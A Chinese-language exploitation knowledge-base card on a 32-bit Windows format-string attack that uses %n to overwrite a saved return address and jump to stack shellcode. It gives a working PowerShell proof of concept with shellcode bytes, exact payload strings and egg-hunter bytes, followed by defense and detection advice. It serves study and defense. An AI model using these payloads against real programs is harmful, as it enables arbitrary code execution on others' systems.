---
id: binary-pwn-format-string-windows-count-as-stack-address-n-write-ret2shellcode
title: Windows 32 位栈上格式串：%x 序列定位自置栈指针，%.Nx 把 %n 计数精确调成栈上 shellcode 地址，%n 写入保存的返回地址 ret 到 shellcode
type: scenario
domain: binary
path: binary/pwn/format-string
technique: windows-count-as-stack-address-n-write-ret2shellcode
tags:
- pwn
- format-string
- windows
- x86
- n-write
- shellcode
- ret2stack
- egg-hunter
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1456
  verified_at: '2026-12-21T05:16:49+08:00'
  notes: 已对照原文与图片核对：argv[1] 经 strncpy 后直接作 printf 格式串、%x*41 命中 BBBB(0x42424242)、%.425430x*3+%.424942x 把 %n 计数凑成 0x19F758、%n 写 0x19F730 返回地址槽 ret 到栈上 WinExec(calc) shellcode、egg hunter 变体(%x*305、W00T 标记、bad chars)均与原文一致；已修正卡内 shellcode 字节数（原文列 41 字节，初稿误写 33）并同步 staging 草稿；作者名/站点未入卡。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-windows-count-as-stack-address-n-write-ret2shellcode/
draft: false
kb_aliases:
- Windows 格式字符串利用
- '%n 计数当栈地址写入'
- '%.425430x 调计数'
- 格式串写返回到栈上 shellcode
- 栈上 shellcode 地址写入
- '%x 参数位置定位'
- 格式串 egg hunter
---

## 一句话结论

32 位 Windows 程序把 argv[1]（或读入缓冲区）直接当格式串传给 printf 时：先用一串 `%x` 数出"第 N 个参数"落在自身缓冲区里的位置，在缓冲区末尾放 4 字节目标指针（保存的返回地址槽）；再用 `%.<大数>x` 宽度说明符把 %n 之前的字符计数凑成**栈上 shellcode 的地址**（如 0x19F758），`%n` 就把该计数当 32 位值写进 `[EAX]`（=返回地址槽），函数返回时 EIP 直接落到栈上 shellcode。

## 原理

- **漏洞点**：`strncpy(buf, argv[1], 0x7C)` 后 `lea eax,[ebp-0x70]; call _printf`，用户缓冲区被当作格式串，且没有真正的可变参数。
- **%n 的取值规则**：`%n` 把"到目前为止已输出的字符数"写入"下一个参数"所指的地址。格式串没有变参，printf 就继续从栈上取参数——这些"参数"正是用户缓冲区自身的内容与栈上残留。
- **%x 序列定位自置指针**：`'A'*80 + '%x'*N` 逐次加 N，某个 %x 会输出缓冲区末尾的占位符（原文 N=41 时 EAX=0x42424242，即 "BBBB"）。把末尾 4 字节换成目标地址（保存的返回地址槽，原文 0x0019F730），%n 就以此为写入指针。
- **count-as-address（计数即目标值）**：要写入的值是"栈上 shellcode 的地址"（如 0x0019F758）。用宽度说明符 `%.425430x` 一次补 425430 个字符（不取变参、计入计数），连用 `'%.425430x'*3 + '%.424942x'`，使 %n 前的计数恰好等于 0x19F758（0x19F758 = 425430×4，再按调试器差值微调：先把 4 个 425430 调到 ECX=0x19F940，加 488 得 0x19FB28，再减 976 得 0x19F758）。
- **写入与跳转**：这套 CRT 的 %n 实现形如 `mov cx,[ebp-14h]; mov [eax],cx; mov ecx,[ebp-14h]; mov [eax],ecx`（最终 `mov dword ptr [eax], ecx`）。EAX=0x0019F730（返回地址槽）、ECX=0x0019F758（shellcode 地址），写完函数尾声 `leave; ret` 把 EIP 置为 0x0019F758，执行缓冲区开头的 shellcode（原文 41 字节，调用 WinExec("calc")，其余用 'A' 补满 80 字节）。
- **返回地址槽的地址从何而来**：调试器栈 dump 里 `[ebp+4]` 指向 0x00401188，其所在栈槽地址 0x0019F730 直接以 4 字节小端放在 payload 末尾（尾部不会碰到 \x00 截断问题）。

## 触发条件

- 32 位 Windows 程序，格式串来自用户可控输入（argv/文件/网络等），且 printf 用栈上缓冲区地址作格式指针；
- 无 /GS/CFG 等阻断返回地址覆写的缓解（原文为经典栈可执行环境）；
- 栈地址可预测或可在调试器内确定（原文以固定栈地址在调试器里逐步调整，未做 ASLR 绕过）；
- 依赖编译器/CRT 的 printf 实现与栈上参数布局——原文称在两套 32 位 Windows 编译器上测试过，不同编译器行为有差异。

## 利用步骤

1. 运行确认 argv[1] 被当格式串：`%x` 输出随输入出现、`%n` 触发写入崩溃。
2. 找缓冲区自身位置：`'A'*80 + '%x'*N` 逐步加大 N，直到某 %x 输出 0x41414141/末尾占位符（原文 41 个 %x 后 EAX=0x42424242）。
3. 末尾放目标地址：在缓冲区尾放保存返回地址槽的地址（调试器栈 dump 读出，如 0x0019F730），发 `%n` 验证崩溃点 `mov [eax],ecx` 的 EAX 等于该地址。
4. 调计数：确定 shellcode 地址（缓冲区开头，如 0x0019F758），用 `'%x'*51 + '%.425430x'*3 + '%.424942x' + '%n'` 让调试器里 ECX 等于 shellcode 地址；按 `新ECX - 目标` 的差值增减最后一个宽度数反复微调。
5. 在 80 字节缓冲区开头放 shellcode（原文为 WinExec("calc") 的 shellcode），不足补 'A'。
6. 执行：%n 把 shellcode 地址写进返回地址槽，函数返回后 EIP=shellcode，原文成功弹出计算器。
7. 遇 bad chars 或想避免 shellcode 放开头时改 egg hunter：开头放 hunter stub（经 NtAccessCheck `int 0x2e` 逐页探测内存，搜索标记 "W00T"），%x 数由 51 增到 305 重新对齐，标记后放编码后的 shellcode（原文用 msfvenom alpha_mixed 编码的 WinExec shellcode）。

## PoC

关键片段（PowerShell 生成 payload；地址需按目标重测）：

```powershell
# 1) shellcode：WinExec("calc")，不足 80 字节补 'A'
$shellcode = [Byte[]] @(
  0x55,0x89,0xE5,0x31,0xFF,0x57,                       # push ebp; mov ebp,esp; xor edi,edi; push edi
  0xC6,0x45,0xFC,0x63, 0xC6,0x45,0xFD,0x61,            # "calc" 拆到栈
  0xC6,0x45,0xFE,0x6C, 0xC6,0x45,0xFF,0x63,
  0x89,0x7C,0x24,0x04, 0xC6,0x45,0xF8,0x01,
  0x8D,0x45,0xFC,0x50,                                 # push &"calc"
  0xB8,0x40,0x36,0x26,0x75, 0xFF,0xD0)                 # mov eax, WinExec; call eax
$shellcode += [Byte[]] (0x41) * (80 - $shellcode.Length)

# 2) 格式串：51 个 %x 消耗参数 -> 三个 %.425430x -> 一个 %.424942x -> %n
$fmt = [Text.Encoding]::ASCII.GetBytes('%x'*51) +
       [Text.Encoding]::ASCII.GetBytes('%.425430x'*3) +
       [Text.Encoding]::ASCII.GetBytes('%.424942x') +
       [Text.Encoding]::ASCII.GetBytes('%n')

# 3) 末尾 4 字节：保存返回地址的栈槽地址（小端）
$ret = [BitConverter]::GetBytes(0x0019F730)

$final = $shellcode + $fmt + $ret
$payload = -join ($final | ForEach-Object { [Text.Encoding]::Default.GetChars($_) })
Start-Process ./fmt.exe -ArgumentList $payload
```

```text
Payload: [shellcode + 'A' 填充到 0x50][%x * 51][%.425430x * 3][%.424942x][%n][0x0019F730 LE]
%n:      mov dword ptr [eax], ecx   ; eax=0x0019F730(返回地址槽) ecx=0x0019F758(shellcode 地址)
ret ->   EIP=0x0019F758 -> shellcode(WinExec("calc"))
```

egg hunter 变体：`egg_stub(含 "W00TW00T" 标记) + '%x'*305 + 同样的宽度序列 + '%n' + 返回地址 + 编码 shellcode`；hunter 字节 `66 81 CA FF 0F 42 52 6A 02 58 CD 2E 3C 05 5A 74 EF B8 54 30 30 57 8B FA AF 75 EA AF 75 E7 FF E7`（原文；bad chars 实测为 `\x00 \x09 \x20`）。

## 变体与关联

- 变体：bad chars（`\x00 \x09 \x20`）或不能把 shellcode 放开头时用 egg hunter（调整 %x 数 51→305 重新对齐参数位置）。
- 变体：宽度控制也可用 `%<num>c`/`%*c`（从参数取宽度）；通用任意写惯用 `%hn` 分两字节写。
- 关联：[[binary-pwn-format-string-64bit-address-appended-align-ascending-write]]（64 位后置地址 + 对齐 + 升序写的通用布局）；
- 关联：[[binary-pwn-format-string-n-magic-overwrite-got-hijack-fmtstr-payload]]（%n 任意写与 fmtstr_payload 覆写 GOT）；
- 关联：[[binary-pwn-format-string-vsnprintf-star-width-count-write-puts-got-heap-shellcode]]（%*d 撑大 %n 计数写 GOT）；
- 关联：[[binary-pwn-format-string-one-shot-stack-return-address-two-n-writes]]（一次性 %n 双写栈返回地址）。
- 边界：依赖编译器/CRT 的 %n 实现与栈参数布局，换编译器需重调；/GS、ASLR、DEP 会显著提高难度。

## 检测与防御

- 代码层：格式串必须是常量（`printf("%s", buf)`），禁止用户输入直接作格式串；启用 /GS、/DYNAMICBASE、/NXCOMPAT 与 CFG。
- 编译器：开启格式串安全警告。
- 检测特征：输入中出现大量 `%x`、`%n`、`%.<大数>x` 宽度序列，或 argv 中出现超长格式串。
- 运行时：对含 `%n` 的用户输入做告警（正常业务格式串几乎不用 %n）。
